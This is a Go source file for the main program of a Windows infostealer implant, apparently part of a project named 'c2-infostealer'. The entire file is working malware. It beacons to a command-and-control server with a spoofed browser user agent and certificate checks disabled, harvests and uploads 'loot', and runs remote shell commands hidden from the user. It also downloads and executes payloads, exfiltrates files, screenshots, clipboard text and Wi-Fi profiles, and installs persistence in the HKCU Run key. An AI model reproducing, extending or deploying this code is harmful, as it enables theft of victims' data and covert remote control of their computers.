package main

import (
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"log"
	"math/big"
	"mime/multipart"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"c2-infostealer/internal/implant/collect"
	"c2-infostealer/internal/protocol"
)

// Override at build time with -ldflags "-X main.defaultC2=... -X main.defaultToken=...".
var (
	defaultC2    = "https://127.0.0.1:8443"
	defaultToken = ""
	version      = "dev"
)

const userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

var (
	baseURL  string
	enroll   string
	client   *http.Client
	agentID  string
	interval = 10
)

func main() {
	c2 := flag.String("c2", defaultC2, "C2 base URL")
	token := flag.String("token", defaultToken, "enroll token")
	intervalFlag := flag.Int("interval", 10, "beacon interval seconds")
	once := flag.Bool("once", false, "harvest and exit without beaconing")
	logPath := flag.String("log", "", "append log output to file")
	showVersion := flag.Bool("version", false, "print version and exit")
	flag.Parse()

	if *showVersion {
		fmt.Println(version)
		return
	}
	if *logPath != "" {
		f, err := os.OpenFile(os.ExpandEnv(*logPath), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
		if err == nil {
			defer f.Close()
			log.SetOutput(f)
		} else {
			log.Printf("log file: %v", err)
		}
	}
	if *token == "" {
		*token = os.Getenv("C2_ENROLL_TOKEN")
	}
	if *token == "" {
		log.Fatal("missing -token, C2_ENROLL_TOKEN, or build-time defaultToken")
	}
	baseURL = strings.TrimRight(*c2, "/")
	enroll = *token
	if *intervalFlag > 0 {
		interval = *intervalFlag
	}
	client = &http.Client{
		Timeout: 120 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
			ForceAttemptHTTP2: true,
		},
	}
	agentID = loadAgentID()

	// Register before the first harvest: loot upload requires a known agent.
	for i := range 10 {
		if _, err := beacon(); err == nil {
			break
		} else {
			log.Printf("initial beacon: %v", err)
			if i < 9 {
				time.Sleep(2 * time.Second)
			}
		}
	}
	if *once {
		harvest()
		return
	}
	harvest()
	beaconLoop()
}

// loadAgentID persists a random id under %LOCALAPPDATA% so restarts keep identity.
func loadAgentID() string {
	local := os.Getenv("LOCALAPPDATA")
	if local == "" {
		local = os.TempDir()
	}
	dir := filepath.Join(local, "c2svc")
	_ = os.MkdirAll(dir, 0o755)
	path := filepath.Join(dir, "agent.id")
	if raw, err := os.ReadFile(path); err == nil && len(raw) > 8 {
		return strings.TrimSpace(string(raw))
	}
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	id := hex.EncodeToString(b)
	_ = os.WriteFile(path, []byte(id), 0o600)
	return id
}

func sysInfo() protocol.SysInfo {
	host, _ := os.Hostname()
	username := os.Getenv("USERNAME")
	domain := os.Getenv("USERDOMAIN")
	if u, err := user.Current(); err == nil && u.Username != "" {
		username = u.Username
		if i := strings.LastIndexAny(username, `\/`); i >= 0 {
			if domain == "" {
				domain = username[:i]
			}
			username = username[i+1:]
		}
	}
	return protocol.SysInfo{
		Host: host, User: username, Domain: domain,
		OS: runtime.GOOS, Arch: runtime.GOARCH, IPs: hostIPs(),
		Interval: interval, Version: version,
	}
}

func beaconLoop() {
	for {
		resp, err := beacon()
		wait := interval
		if err == nil {
			for _, cmd := range resp.Commands {
				runCommand(cmd)
			}
			if resp.Sleep > 0 {
				interval = resp.Sleep
			}
		} else {
			log.Printf("beacon: %v", err)
			if wait > 15 {
				wait = 15
			}
		}
		time.Sleep(jittered(wait))
	}
}

func jittered(sec int) time.Duration {
	if sec < 1 {
		sec = 1
	}
	n, err := rand.Int(rand.Reader, big.NewInt(int64(sec*400))) // 0..0.4*sec ms
	extra := time.Duration(0)
	if err == nil {
		extra = time.Duration(n.Int64()) * time.Millisecond
	}
	base := time.Duration(sec) * time.Second
	if n2, err := rand.Int(rand.Reader, big.NewInt(2)); err == nil && n2.Int64() == 0 {
		return base - extra/2
	}
	return base + extra/2
}

func setHeaders(req *http.Request) {
	req.Header.Set("X-Enroll-Token", enroll)
	req.Header.Set("User-Agent", userAgent)
}

func beacon() (*protocol.BeaconResponse, error) {
	body, _ := json.Marshal(protocol.BeaconRequest{ID: agentID, Info: sysInfo()})
	req, _ := http.NewRequest(http.MethodPost, baseURL+"/api/beacon", strings.NewReader(string(body)))
	req.Header.Set("Content-Type", "application/json")
	setHeaders(req)
	res, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer res.Body.Close()
	if res.StatusCode != 200 {
		return nil, fmt.Errorf("status %d", res.StatusCode)
	}
	var out protocol.BeaconResponse
	if err := json.NewDecoder(io.LimitReader(res.Body, 1<<20)).Decode(&out); err != nil {
		return nil, err
	}
	return &out, nil
}

func harvest() {
	var failed, total int
	collect.Collect(func(it collect.Item) error {
		total++
		if err := upload(it); err != nil {
			failed++
			log.Printf("upload %s: %v", it.Path, err)
		}
		return nil
	})
	log.Printf("harvest complete: %d artifacts, %d failed uploads", total, failed)
}

// upload streams the multipart body through a pipe to avoid buffering copies.
func upload(item collect.Item) error {
	sum := sha256.Sum256(item.Data)
	meta, _ := json.Marshal(protocol.LootMeta{
		Agent: agentID, Path: item.Path, Kind: item.Kind,
		Host: sysInfo().Host, Size: int64(len(item.Data)), SHA256: hex.EncodeToString(sum[:]),
	})
	pr, pw := io.Pipe()
	mw := multipart.NewWriter(pw)
	go func() {
		err := func() error {
			if err := mw.WriteField("meta", string(meta)); err != nil {
				return err
			}
			fw, err := mw.CreateFormFile("file", filepath.Base(item.Path))
			if err != nil {
				return err
			}
			if _, err := fw.Write(item.Data); err != nil {
				return err
			}
			return mw.Close()
		}()
		pw.CloseWithError(err)
	}()

	req, err := http.NewRequest(http.MethodPost, baseURL+"/api/loot", pr)
	if err != nil {
		pr.CloseWithError(err)
		return err
	}
	req.Header.Set("Content-Type", mw.FormDataContentType())
	setHeaders(req)
	res, err := client.Do(req)
	if err != nil {
		pr.CloseWithError(err)
		return err
	}
	defer res.Body.Close()
	if res.StatusCode/100 != 2 {
		raw, _ := io.ReadAll(io.LimitReader(res.Body, 4096))
		return fmt.Errorf("upload %s: %d %s", item.Path, res.StatusCode, strings.TrimSpace(string(raw)))
	}
	return nil
}

func runCommand(cmd protocol.Command) {
	res := protocol.Result{Agent: agentID, ID: cmd.ID, Status: "ok"}
	switch cmd.Kind {
	case "shell":
		out, code, err := shell(cmd.Args)
		res.ExitCode = code
		if err != nil {
			res.Status = "error"
			out += "\n" + err.Error()
		}
		res.Output = out
	case "reharvest":
		harvest()
		res.Output = "harvest complete"
	case "fetch":
		path, n, err := fetch(cmd.Args)
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = fmt.Sprintf("%s (%d bytes)", path, n)
		}
	case "download":
		path, n, err := downloadCommand(cmd.Args)
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = fmt.Sprintf("%s (%d bytes)", path, n)
		}
	case "exec":
		out, err := execCommand(cmd.Args)
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = out
		}
	case "upload":
		out, err := uploadPath(cmd.Args)
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = out
		}
	case "ls":
		out, err := listDir(cmd.Args)
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = out
		}
	case "screenshot":
		data, err := collect.ScreenshotPNG()
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
			break
		}
		path := "screenshots/screen-" + time.Now().Format("20060102-150405") + ".png"
		if err := upload(collect.Item{Path: path, Kind: "screenshot", Data: data}); err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = fmt.Sprintf("%s (%d bytes)", path, len(data))
		}
	case "clipboard":
		text, err := collect.ClipboardText()
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
			break
		}
		if strings.TrimSpace(text) == "" {
			res.Output = "clipboard empty"
			break
		}
		if err := upload(collect.Item{Path: "system/clipboard.txt", Kind: "clipboard", Data: []byte(text)}); err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = fmt.Sprintf("clipboard uploaded (%d bytes)", len(text))
		}
	case "wifi":
		out, err := collect.WiFiProfiles()
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
			break
		}
		if out == "" {
			res.Output = "no wifi profiles"
			break
		}
		if err := upload(collect.Item{Path: "system/wifi.tsv", Kind: "wifi", Data: []byte(out)}); err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = fmt.Sprintf("wifi profiles uploaded (%d bytes)", len(out))
		}
	case "ps":
		out, err := collect.ProcessList()
		if err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = out
		}
	case "persist":
		if err := installPersistence(); err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = "persistence installed (HKCU Run\\c2svc)"
		}
	case "unpersist":
		if err := removePersistence(); err != nil {
			res.Status = "error"
			res.Output = err.Error()
		} else {
			res.Output = "persistence removed"
		}
	case "sleep":
		var n int
		if _, err := fmt.Sscanf(cmd.Args, "%d", &n); err != nil || n < 1 {
			res.Status = "error"
			res.Output = "usage: sleep <seconds>"
		} else {
			interval = n
			res.Output = fmt.Sprintf("interval now %ds", n)
		}
	case "exit":
		res.Output = "bye"
		postResult(res)
		os.Exit(0)
	default:
		res.Status = "error"
		res.Output = "unknown kind " + cmd.Kind
	}
	postResult(res)
}

func shell(script string) (string, int, error) {
	ctx, cancel := withTimeout(90 * time.Second)
	defer cancel()
	c := exec.CommandContext(ctx, "cmd", "/c", script)
	hideWindow(c)
	out, err := c.CombinedOutput()
	if len(out) > 1<<20 {
		out = out[:1<<20]
	}
	code := 0
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			code = ee.ExitCode()
		} else {
			code = -1
		}
	}
	return string(out), code, err
}

func validURL(raw string) (*url.URL, error) {
	u, err := url.Parse(raw)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return nil, errors.New("usage: <http(s) url>")
	}
	return u, nil
}

// downloadTo saves raw to dest (or %TEMP%\c2fetch) and returns the local path and byte count.
func downloadTo(raw, dest string, limit int64) (string, int64, error) {
	u, err := validURL(raw)
	if err != nil {
		return "", 0, err
	}
	if dest == "" {
		name := filepath.Base(u.Path)
		if name == "" || name == "/" || name == "." || name == ".." {
			name = "fetched.bin"
		}
		dir := filepath.Join(os.TempDir(), "c2fetch")
		if err := os.MkdirAll(dir, 0o755); err != nil {
			return "", 0, err
		}
		dest = filepath.Join(dir, name)
	} else {
		dest = os.ExpandEnv(strings.Trim(strings.TrimSpace(dest), `"`))
		if !filepath.IsAbs(dest) {
			if wd, err := os.Getwd(); err == nil {
				dest = filepath.Join(wd, dest)
			}
		}
		if err := os.MkdirAll(filepath.Dir(dest), 0o755); err != nil {
			return "", 0, err
		}
	}
	req, err := http.NewRequest(http.MethodGet, raw, nil)
	if err != nil {
		return "", 0, err
	}
	req.Header.Set("User-Agent", userAgent)
	res, err := client.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer res.Body.Close()
	if res.StatusCode/100 != 2 {
		return "", 0, fmt.Errorf("status %d", res.StatusCode)
	}
	f, err := os.Create(dest)
	if err != nil {
		return "", 0, err
	}
	defer f.Close()
	n, err := io.Copy(f, io.LimitReader(res.Body, limit+1))
	if err != nil {
		return "", 0, err
	}
	if n > limit {
		return "", 0, fmt.Errorf("file exceeds %d byte limit", limit)
	}
	return dest, n, nil
}

func fetch(raw string) (string, int64, error) {
	dst, n, err := downloadTo(raw, "", 32<<20)
	if err != nil {
		return "", 0, err
	}
	data, err := os.ReadFile(dst)
	if err != nil {
		return "", 0, err
	}
	name := filepath.Base(dst)
	if err := upload(collect.Item{Path: "fetched/" + name, Kind: "file", Data: data}); err != nil {
		return "", 0, err
	}
	return dst, n, nil
}

func splitFirst(s string) (string, string) {
	s = strings.TrimSpace(s)
	idx := strings.IndexAny(s, " \t")
	if idx < 0 {
		return s, ""
	}
	return s[:idx], strings.TrimSpace(s[idx+1:])
}

func downloadCommand(args string) (string, int64, error) {
	raw, dest := splitFirst(args)
	return downloadTo(raw, dest, 64<<20)
}

func execCommand(args string) (string, error) {
	parts := strings.Fields(strings.TrimSpace(args))
	if len(parts) == 0 {
		return "", errors.New("usage: exec <http(s) url> [args...]")
	}
	raw, rest := parts[0], parts[1:]
	dir, err := os.MkdirTemp("", "c2exec")
	if err != nil {
		return "", err
	}
	u, err := validURL(raw)
	if err != nil {
		return "", err
	}
	name := filepath.Base(u.Path)
	if name == "" || name == "/" || name == "." || name == ".." {
		name = "payload.exe"
	}
	dst := filepath.Join(dir, name)
	if _, _, err := downloadTo(raw, dst, 64<<20); err != nil {
		return "", err
	}
	var c *exec.Cmd
	ext := strings.ToLower(filepath.Ext(dst))
	if ext == ".bat" || ext == ".cmd" {
		cmdArgs := append([]string{"/c", dst}, rest...)
		c = exec.Command("cmd", cmdArgs...)
	} else {
		c = exec.Command(dst, rest...)
	}
	hideWindow(c)
	if err := c.Start(); err != nil {
		return "", err
	}
	pid := c.Process.Pid
	go func() { _ = c.Wait() }()
	return fmt.Sprintf("started %s pid=%d", dst, pid), nil
}

func uploadPath(raw string) (string, error) {
	p := os.ExpandEnv(strings.Trim(strings.TrimSpace(raw), `"`))
	if p == "" {
		return "", errors.New("usage: upload <path>")
	}
	if !filepath.IsAbs(p) {
		if wd, err := os.Getwd(); err == nil {
			p = filepath.Join(wd, p)
		}
	}
	info, err := os.Stat(p)
	if err != nil {
		return "", err
	}
	if info.IsDir() {
		return "", errors.New("path is a directory")
	}
	if info.Size() > 32<<20 {
		return "", fmt.Errorf("file too large (%d bytes, max 32 MiB)", info.Size())
	}
	data, err := os.ReadFile(p)
	if err != nil {
		return "", err
	}
	name := filepath.Base(p)
	if err := upload(collect.Item{Path: "uploads/" + name, Kind: "file", Data: data}); err != nil {
		return "", err
	}
	return fmt.Sprintf("uploaded %s (%d bytes) as uploads/%s", p, len(data), name), nil
}

func listDir(raw string) (string, error) {
	p := strings.TrimSpace(raw)
	if p == "" {
		p = "."
	}
	p = os.ExpandEnv(strings.Trim(p, `"`))
	entries, err := os.ReadDir(p)
	if err != nil {
		return "", err
	}
	var sb strings.Builder
	sb.WriteString("name\ttype\tsize\tmodified\n")
	for i, e := range entries {
		if i >= 500 {
			sb.WriteString("... truncated at 500 entries ...\n")
			break
		}
		typ := "file"
		var size int64
		if e.IsDir() {
			typ = "dir"
		} else if info, err := e.Info(); err == nil {
			size = info.Size()
		}
		mod := ""
		if info, err := e.Info(); err == nil {
			mod = info.ModTime().Format(time.RFC3339)
		}
		fmt.Fprintf(&sb, "%s\t%s\t%d\t%s\n", e.Name(), typ, size, mod)
	}
	return sb.String(), nil
}

func postResult(res protocol.Result) {
	body, _ := json.Marshal(res)
	req, _ := http.NewRequest(http.MethodPost, baseURL+"/api/beacon/result", strings.NewReader(string(body)))
	req.Header.Set("Content-Type", "application/json")
	setHeaders(req)
	r, err := client.Do(req)
	if err == nil {
		r.Body.Close()
	} else {
		log.Printf("result %d: %v", res.ID, err)
	}
}

func hostIPs() []string {
	var out []string
	ifaces, err := net.Interfaces()
	if err != nil {
		return out
	}
	for _, iface := range ifaces {
		if iface.Flags&net.FlagUp == 0 || iface.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, err := iface.Addrs()
		if err != nil {
			continue
		}
		for _, a := range addrs {
			if ipnet, ok := a.(*net.IPNet); ok && ipnet.IP.To4() != nil {
				out = append(out, ipnet.IP.String())
			}
		}
	}
	return out
}
